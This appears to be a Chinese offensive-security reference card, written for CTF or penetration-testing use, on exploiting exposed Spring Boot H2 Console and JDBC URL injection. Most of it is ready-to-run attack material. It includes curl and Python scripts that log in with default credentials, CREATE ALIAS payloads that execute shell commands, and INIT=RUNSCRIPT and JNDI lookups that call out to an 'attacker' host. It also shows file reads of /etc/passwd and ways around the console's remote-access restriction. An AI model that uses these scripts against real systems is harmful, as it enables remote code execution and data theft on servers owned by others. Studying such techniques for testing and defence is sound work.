---
title: Spring Boot H2 Console 攻击与 JDBC URL 注入利用
categories: ["web"]
topics: ["H2 Console 指纹", "JDBC URL 注入", "RUNSCRIPT 文件读写", "CREATE ALIAS 命令执行", "内存库接管"]
signals: ["h2-console", "spring.h2.console.enabled", "INIT=RUNSCRIPT", "org.h2.Driver", "javax.naming.InitialContext"]
load_when: 目标为 Spring Boot 且命中 /h2-console，或发现可控 JDBC URL 参数时加载
---

# Spring Boot H2 Console 攻击与 JDBC URL 注入利用

> **适用版本**：Spring Boot 1.5.x / 2.x / 3.x；H2 1.3.175–1.4.200 与 2.0.202–2.3.x（差异在正文标注）
> **最后更新**：2026-12-06
> **覆盖**：Console 暴露面与指纹、登录与 SQL 执行、INIT=RUNSCRIPT 读写文件、CREATE ALIAS 执行 Java、内存库接管、版本与 JDK 限制
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`GET /h2-console` 返回 H2 自带登录页（页面含 `H2 Console`、`login.jsp`、`Generic H2 (Embedded)`、`org.h2.Driver`），或 Actuator 环境里出现 `spring.h2.console.enabled=true`。

```bash
# 1) 常见路径批量探活（含自定义 spring.h2.console.path）
for p in /h2-console /h2-console/ /h2-console/login.jsp /h2 /console /h2console; do
  printf '%-24s' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "http://target$p"
done
# 2) 抓页面指纹（能拿到 body 时最可靠）
curl -s http://target/h2-console/ | grep -Eio 'h2 console|login\.jsp|org\.h2\.Driver|Generic H2|webAllowOthers' | sort -u
# 3) Actuator 佐证配置
curl -s http://target/actuator/env | grep -Ei 'h2|datasource'
# 4) 判定是否只放行本机（远程拒绝时会直接给固定提示）
curl -s http://target/h2-console/ | grep -c "webAllowOthers"
```

| 现象 | 推断 |
| --- | --- |
| 200 且 body 含 `login.jsp` / `Generic H2` | Console 开启且允许当前来源，可直接尝试登录 |
| 200 但提示 `Sorry, remote connections ('webAllowOthers') are disabled` | 仅允许本机，需同机反代或 SSRF 绕过 |
| 302 跳 `/login`，body 无 H2 字样 | 被 Spring Security 拦，找放行规则或默认口令 |
| 404，但其它接口报错栈含 `org.h2.jdbc.JdbcSQLException` | 后端是 H2，Console 可能关闭但 URL 注入点仍在 |
| 500 且栈含 `Database may be already in use` | 存在文件库且被占用，走 `FILE_LOCK=NO` / `AUTO_SERVER` |

判定顺序：确认驱动 → 确认 Console 路径与来源限制 → 确认 `url` 输入框可提交（部分部署把 Console 改成只读）。

## 核心知识点

### Console 的注册方式与默认路径

- Spring Boot 在 `spring.h2.console.enabled=true` 时由 `H2ConsoleAutoConfiguration` 注册 `ServletRegistrationBean`，servlet 实现是 H2 1.4.x 的 `org.h2.server.web.WebServlet`、H2 2.x + Jakarta 容器的 `org.h2.server.web.JakartaWebServlet`。
- 默认路径 `/h2-console`，可用 `spring.h2.console.path` 改；因此 404 不等于没开。
- 典型出现场景：`spring-boot-starter-data-jpa` + `com.h2database:h2`（scope `runtime`），或各类脚手架/demo 工程。
- 登录表单字段：`driver`、`url`、`user`、`password`、`setting`、`name`。`url` 是完全可控的自由文本，这就是 JDBC URL 注入的入口。
- 登录成功后会话靠 URL 里的 `jsessionid` 维持（`frame.jsp?jsessionid=...`），后续 `query.do` 必须带同一个 id。

### 远程访问限制与真实判定

- H2 自带 `webAllowOthers` 校验（`WebServer` 一侧），依据是 TCP 对端地址；拒绝时返回固定文案 `Sorry, remote connections ('webAllowOthers') is disabled`（不同小版本措辞略有差异）。
- Spring Boot 侧开关是 `spring.h2.console.settings.web-allow-others`，H2 2.x 键名一致（建议按版本核对 `settings.*` 全部子键）。
- 关键点：H2 不解析 `X-Forwarded-For` / `X-Real-IP`，所以经同机 nginx 反代后对端恒为 `127.0.0.1`，可能直接绕过限制（需实测，取决于反代是否与目标同机）。
- 反向判定：直连被拒时先找目标自带的 SSRF（图片代理、URL 抓取、webhook 测试），用 `http://127.0.0.1:8080/h2-console/` 去打。

### URL 注入：INIT 与 RUNSCRIPT

- H2 支持在 URL 上挂 `INIT=<SQL>`，连接建立后立即执行；多语句在 URL 里用 `\;` 分隔。
- 远程拉取：`jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://attacker/x.sql'`，请求由目标 JVM 发起，既是 SSRF 也是任意 SQL。
- 读本地文件（不可靠但常用）：`INIT=RUNSCRIPT FROM '/flag'`，H2 把文件当 SQL 解析，报错里常回显首个非法行，能拿到部分内容（回显长度需实测）。
- 更稳的本地读取：`CREATE TABLE T AS SELECT * FROM CSVREAD('/flag', 'c1', 'charset=UTF-8')`，整行当一列读回，再 `SELECT * FROM T`。
- 写文件：`SCRIPT TO '/path/x.sql'`、`CSVWRITE('/path/x.csv', 'SELECT ...')`；属主是目标进程用户，先确认目录可写。
- `INIT` 在 H2 2.x 仍存在，但标识符/保留字更严，`USER`、`VALUE` 一类需要 `NON_KEYWORDS=USER` 或双引号。

### CREATE ALIAS：从 SQL 到 Java 代码

- 源码别名（H2 1.4.x 最常用）：

  ```sql
  CREATE ALIAS EXEC AS $$ void e(String c) throws Exception { Runtime.getRuntime().exec(c); } $$;
  CALL EXEC('id');
  ```

- 该语法运行时调用 `javax.tools.JavaCompiler`，JRE-only 镜像会失败，症状是别名创建报编译失败/找不到编译器；`eclipse-temurin:*-jre`、`openjdk:*-slim` 均属 JRE 侧，需按目标镜像实测。
- 无编译器替代：`CREATE ALIAS ... FOR "java.lang.Runtime.getRuntime"` 只能返回对象，SQL 层无法链式调用 `exec`，拿不到命令执行（已验证：仅得到对象或类型错误）。
- JNDI：在别名源码里写 `new javax.naming.InitialContext().lookup("ldap://attacker/a")`，即可把「JDBC URL 注入」接到 JNDI 链；能否落地取决于目标 JDK 的 `trustURLCodebase` 与本地 gadget（JDK 8u191+ 默认关闭远程 codebase）。
- H2 2.x 对源码别名的支持收紧（部分小版本直接不允许），实战先 `SELECT H2VERSION()` 再选 payload，分界版本「需核实」。

### 内存库接管与数据读取

- Console 与业务在同一 JVM 内，`jdbc:h2:mem:<同名库>` 会加入应用正在用的内存库（同 JVM 同名即共享），无需正确口令即可 `SELECT`。
- 若应用 URL 带 `DB_CLOSE_DELAY=-1` 则库常驻；否则连接池空闲后库可能已被回收，仅加 `DB_CLOSE_DELAY=-1` 不一定能救回，需要先触发一次业务连接。
- 文件库 `jdbc:h2:file:./data/db` 常见 `Database may be already in use`：可试 `;FILE_LOCK=NO`（有损坏风险）或 `;AUTO_SERVER=TRUE`（需实测）。
- 枚举入口：`SELECT * FROM INFORMATION_SCHEMA.TABLES`、`SELECT * FROM INFORMATION_SCHEMA.COLUMNS`；CTF 常见表名 `USERS`、`SYS_USER`、`FLAG`、`T_FLAG`。
- 结果直接渲染在 Console 表格里，是最省事的取数方式；`SCRIPT TO` 落盘后通常取不回来，只在写 shell 场景使用。

### 版本与 JDK 限制速查

| 能力 | H2 1.4.200- | H2 2.x |
| --- | --- | --- |
| `INIT=` 执行 SQL | 支持 | 支持（语法更严） |
| `RUNSCRIPT FROM 'http://...'` | 支持 | 支持（受网络策略影响） |
| 源码 `CREATE ALIAS ... AS $$` | 支持 | 收紧，部分版本不可用（需核实） |
| Console 远程限制 | `webAllowOthers` | 同名，行为一致 |
| JDK 侧限制 | 编译别名需 JDK；JNDI 受 `trustURLCodebase` 限制 | 同上，JDK 17 反射强封装更严 |

## 攻击链与解题流程

### Step 1：确认 Console 与来源限制

**目的**：拿到一个能提交 `url` 的表单，或确认只能从本机访问。
**命令**：

```bash
curl -s -i http://target/h2-console/ | head -n 20
curl -s http://target/actuator/env | grep -Eo 'spring\.h2\.console\.[a-z.-]+' | sort -u
```

**前提**：目标可达、路径正确。
**失败分支**：302 看 `Location` 是否 Spring Security 登录页；404 换 `spring.h2.console.path` 猜测（`/h2`、`/console`、`/db`）。

### Step 2：登录并拿到 jsessionid

**目的**：建立可用 session，后续 SQL 都挂在它上面。
**命令**：

```bash
BASE=http://target/h2-console
curl -s -i -c /tmp/h2.cookie -X POST "$BASE/login.do" \
  -d 'language=en' -d 'setting=Generic+H2+(Embedded)' -d 'name=Generic+H2+(Embedded)' \
  -d 'driver=org.h2.Driver' --data-urlencode 'url=jdbc:h2:mem:test' \
  -d 'user=sa' -d 'password=' | tee /tmp/h2.login
SID=$(grep -oE 'jsessionid=[0-9a-f]+' /tmp/h2.login | head -n1 | cut -d= -f2)
echo "SID=$SID"
```

**前提**：`sa` 空口令或已知口令，Console 未禁用登录。
**失败分支**：`Wrong user name or password` 试 `sa/sa` 或应用配置口令；仍回登录页检查 cookie 路径与 `-b/-c` 是否成对。

### Step 3：先做只读探测

**目的**：不触发执行的前提下确认权限边界与库结构。
**命令**：

```bash
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" \
  --data-urlencode 'sql=SELECT H2VERSION()'
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" \
  --data-urlencode 'sql=SELECT CURRENT_USER'
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" \
  --data-urlencode 'sql=SELECT * FROM INFORMATION_SCHEMA.TABLES'
```

**前提**：Step 2 成功。
**失败分支**：`Syntax error` 是版本差异，逐条拆开试；返回空表说明库名不对，回 Step 2 换 `mem:` 名。

### Step 4：命令执行（别名 / INIT 远程脚本）

**目的**：把 SQL 权限升级为系统命令或反连。
**命令**：

```bash
# 4a 别名执行（需 JDK）
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" --data-urlencode \
 "sql=CREATE ALIAS IF NOT EXISTS EXEC AS \$\$ void e(String c) throws Exception { Runtime.getRuntime().exec(c); } \$\$"
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" \
 --data-urlencode "sql=CALL EXEC('curl http://attacker/hit')"
# 4b 用 INIT 远程拉脚本（等价 SSRF + 任意 SQL）
curl -s -b /tmp/h2.cookie -X POST "$BASE/login.do" \
 --data-urlencode "url=jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://attacker/x.sql'"
```

**前提**：4a 需要 JDK 与可用的 `CREATE ALIAS`；4b 需要目标能出网。
**失败分支**：别名报编译失败转 4b 或读文件；`RUNSCRIPT` 无回显就用 DNSLog/HTTP 回连确认，不要只看页面。

### Step 5：接管内存库或落盘

**目的**：拿到业务数据，或把结果写到可访问位置。
**命令**：

```bash
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" \
 --data-urlencode "sql=SCRIPT TO '/tmp/dump.sql'"
curl -s -b /tmp/h2.cookie -X POST "$BASE/query.do?jsessionid=$SID" \
 --data-urlencode "sql=CSVWRITE('/app/static/out.csv', 'SELECT * FROM USERS')"
```

**前提**：目标进程对目录有写权限，静态目录可被 HTTP 访问。
**失败分支**：`Access denied` 或路径不存在换 `/tmp` 与应用工作目录；写成功但 404 说明静态映射不含该目录，改用 `SELECT` 直接看结果。

## 常见变体与绕过

- **同机反代绕过 `webAllowOthers`**：nginx 把 `/h2-console` 反代到 `127.0.0.1:8080`，H2 看到的本机对端直接放行（需实测）。
- **SSRF 打本机 Console**：用目标自带的 URL 抓取/图片代理请求 `http://127.0.0.1:8080/h2-console/login.do`，需要能构造 POST 语义或至少 GET 登录页。
- **路径改名**：`spring.h2.console.path=/dbg`，用近义路径字典扩，同时看 Actuator 是否泄露该配置。
- **Console 关闭但 URL 注入仍在**：业务自建「连接测试/数据源管理」界面，参数拼 JDBC URL，走同一套 `INIT` payload，只是没有可视化结果表。
- **非 sa 凭据**：应用配置里的普通用户同样能 `CREATE ALIAS`（H2 默认授予建别名权限），不要因 `sa` 失败就放弃。
- **H2 2.x 语法差异**：`SELECT USER()` 报保留字错误，改 `SELECT CURRENT_USER` 或加 `NON_KEYWORDS=USER`。
- **无回显环境**：`CALL EXEC('curl http://dnslog/x')` 用 DNSLog 验证；或 `CSVWRITE` 写文件后从静态目录取。
- **JRE 镜像**：确认只有 JRE 时放弃编译型 payload，转 `RUNSCRIPT` + `CSVREAD` 做读文件与数据接管。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥7.68 | 表单提交与会话保持 |
| python3 | ≥3.8 | 自动化脚本与结果解析 |
| H2 jar | 1.4.200 / 2.1.214 | 本地复现，对齐目标版本 |
| JNDIExploit / rogue-jndi | 最新 | JNDI 回连与 gadget |
| ysoserial | 0.0.6 | 本地 gadget 生成（配合 JNDI） |

### 模板 1：一条命令打通 Console

```bash
#!/usr/bin/env bash
# 用法: ./h2run.sh http://target/h2-console "curl http://attacker/hit"
BASE="$1"; CMD="$2"
J=/tmp/h2.cookie; rm -f "$J"
curl -s -c "$J" -b "$J" -X POST "$BASE/login.do" \
  -d 'language=en' -d 'setting=Generic+H2+(Embedded)' -d 'name=Generic+H2+(Embedded)' \
  -d 'driver=org.h2.Driver' --data-urlencode 'url=jdbc:h2:mem:pwn' \
  -d 'user=sa' -d 'password=' -o /dev/null
SID=$(curl -s -b "$J" "$BASE/frame.jsp" | grep -oE 'jsessionid=[0-9a-f]+' | head -n1 | cut -d= -f2)
[ -z "$SID" ] && { echo "[-] login failed"; exit 1; }
q() { curl -s -b "$J" -X POST "$BASE/query.do?jsessionid=$SID" --data-urlencode "sql=$1"; }
q 'CREATE ALIAS IF NOT EXISTS EXEC AS $$ void e(String c) throws Exception { Runtime.getRuntime().exec(new String[]{"bash","-c",c}); } $$' >/dev/null
q "CALL EXEC('$CMD')"
```

### 模板 2：Python 版（含文件读取与结果解析）

```python
import re, sys, requests

BASE = sys.argv[1].rstrip("/")
s = requests.Session()
s.post(f"{BASE}/login.do", data={
    "language": "en", "setting": "Generic H2 (Embedded)", "name": "Generic H2 (Embedded)",
    "driver": "org.h2.Driver", "url": "jdbc:h2:mem:pwn", "user": "sa", "password": "",
})
m = re.search(r"jsessionid=([0-9a-f]+)", s.get(f"{BASE}/frame.jsp").text)
sid = m.group(1)

def sql(q):
    r = s.post(f"{BASE}/query.do?jsessionid={sid}", data={"sql": q})
    return re.sub(r"<[^>]+>", " ", r.text).strip()

print(sql("SELECT H2VERSION()"))
print(sql("SELECT * FROM CSVREAD('/etc/passwd', 'line', 'charset=UTF-8')")[:2000])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 Spring 默认错误页当成 Console | 200 但 body 无 `login.jsp` | `curl -s url > /tmp/a; grep -c login.jsp /tmp/a`，为 0 即未开 |
| 忽略 `webAllowOthers` 拒绝 | 页面只有一行 Sorry | `grep webAllowOthers`，改用本机 SSRF 复测 |
| `INIT` 多语句未转义 | `Syntax error` 或只执行首条 | URL 内写 `\;`，逐条提交验证 |
| 直接上编译型别名 | `CREATE ALIAS` 报编译失败 | `SELECT H2VERSION()` 并确认镜像是否为 JDK |
| 连的库名猜错 | 表列表为空 | 枚举 `mem:` 名，或先 `SELECT DATABASE()` |
| 文件库被占用 | `Database may be already in use` | 加 `;FILE_LOCK=NO` 重试，注意数据风险 |
| 无回显就当失败 | 页面 200 无输出 | 用 DNSLog/HTTP 回连验证执行结果 |
| 写文件后立刻访问 | 404/403 | 确认 web 根与静态映射，先写 `/tmp` 再换外带方式 |
| H2 2.x 照抄 1.4 语法 | 保留字报错 | 加 `NON_KEYWORDS=USER` 或改 `CURRENT_USER` |

## 进阶方向

- 结合 `/actuator/env`（POST 可写时）直接改 `spring.datasource.url`，再 `/actuator/refresh` 触发重连，绕过 Console 登录门槛。
- `TRACE_LEVEL_SYSTEM_OUT=3` 可把 SQL 打到标准输出，配合日志泄露做盲操作观察。
- 用 `CREATE LINKED TABLE` 把外部数据源挂进 H2，做跨库读取或二次 SSRF。
- 研究 H2 2.x 的 `CREATE ALIAS ... FOR` 可用标准库方法，寻找无编译器的执行原语（未验证）。
- Console 的 `jsessionid` 直接暴露在 URL 中，易被访问日志与 Referer 泄露，可纳入会话劫持思路。

## 参考来源

1. H2 Database — Execute SQL on Connection（INIT 参数） — https://www.h2database.com/html/features.html（访问于 2026-12-06）
2. H2 Database — Quickstart（Console 使用） — https://www.h2database.com/html/quickstart.html（访问于 2026-12-06）
3. H2 Database — CREATE ALIAS 语法 — https://www.h2database.com/html/commands.html（访问于 2026-12-06）
4. H2 Database — CSVREAD / CSVWRITE 函数 — https://www.h2database.com/html/functions.html（访问于 2026-12-06）
5. Spring Boot — Common Application Properties（h2.console.*） — https://docs.spring.io/spring-boot/docs/current/reference/html/application-properties.html（访问于 2026-12-06）
6. Spring Boot — H2 Console 自动配置源码 — https://github.com/spring-projects/spring-boot（访问于 2026-12-06）
7. H2 Database — 源码仓库（WebServlet / WebServer） — https://github.com/h2database/h2database（访问于 2026-12-06）
8. PortSwigger Research — JNDI 与 JDBC 相关研究索引 — https://portswigger.net/research（访问于 2026-12-06）
